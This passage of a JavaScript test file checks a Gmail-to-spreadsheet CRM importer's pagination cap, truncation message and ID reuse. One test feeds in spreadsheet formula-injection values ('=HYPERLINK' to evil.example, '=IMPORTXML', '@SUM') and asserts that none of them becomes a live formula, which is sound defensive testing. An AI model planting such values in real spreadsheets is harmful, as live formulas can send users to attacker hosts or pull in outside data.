    ],
  });
  assert.equal(rt.call('importGmailThreads').imported, 2);
  assert.deepEqual(rt.formulas('CRM Contacts'), [], 'no cell became a live formula');
  const rows = rowsOf(rt, 'CRM Contacts');
  assert.equal(rows[0].Name, '=HYPERLINK("https://evil.example","Click")', 'a display name with escaped quotes is read whole');
  assert.equal(rows[0].Email, 'eve@evil.example');
  assert.match(rows[0]['Last Email Subject'], /^=IMPORTXML/);
  assert.match(rows[1].Name, /^@SUM/);
});

test('Gmail import: reads all pages up to 500 threads and says so when it stopped early', () => {
  const rt = newRuntime();
  setUp(rt);
  const many = n => Array.from({ length: n }, (_, i) => thread(`t${i}`, `Subject ${i}`, [`Person ${i} <p${i}@corp${i}.example>`, '2026-03-01T10:00:00Z']));
  installGmail(rt, { threads: many(250) });
  const result = rt.call('importGmailThreads');
  assert.deepEqual([result.imported, result.threadsScanned, result.truncated], [250, 250, false]);
  assert.deepEqual(plain(rt.eval('__gmailCalls.getThreads')), [[0, 100], [100, 100], [200, 100]]);
  assert.equal(new Set(rowsOf(rt, 'CRM Contacts').map(r => r['Contact ID'])).size, 250);

  const big = newRuntime();
  setUp(big);
  installGmail(big, { threads: many(620) });
  const capped = big.call('importGmailThreads');
  assert.deepEqual([capped.imported, capped.threadsScanned, capped.truncated], [500, 500, true]);
  assert.match(capped.message, /Only the 500 most recent labelled threads were read/);
});

test('record IDs are never reused, also after the last contact is deleted', () => {
  const rt = newRuntime();
  setUp(rt);
  addContacts(rt, PEOPLE.slice(0, 3));
  rt.call('createReminder', 'CON000003', '2030-01-01', 'Call Cy', '');
  rt.eval("SpreadsheetApp.getActiveSpreadsheet().getSheetByName('CRM Contacts').deleteRow(4)");
  rt.eval("SpreadsheetApp.getActiveSpreadsheet().getSheetByName('Follow-up Reminders').deleteRow(2)");
  const [again] = addContacts(rt, [{ name: 'Fay Lim', email: 'fay@example.org' }]);
  assert.equal(again.id, 'CON000004', 'CON000003 belonged to a deleted contact and is not reissued');
  assert.equal(rt.callFromClient('createReminder', '', '2030-01-02', 'Another', '').reminderId, 'REM000002');
});
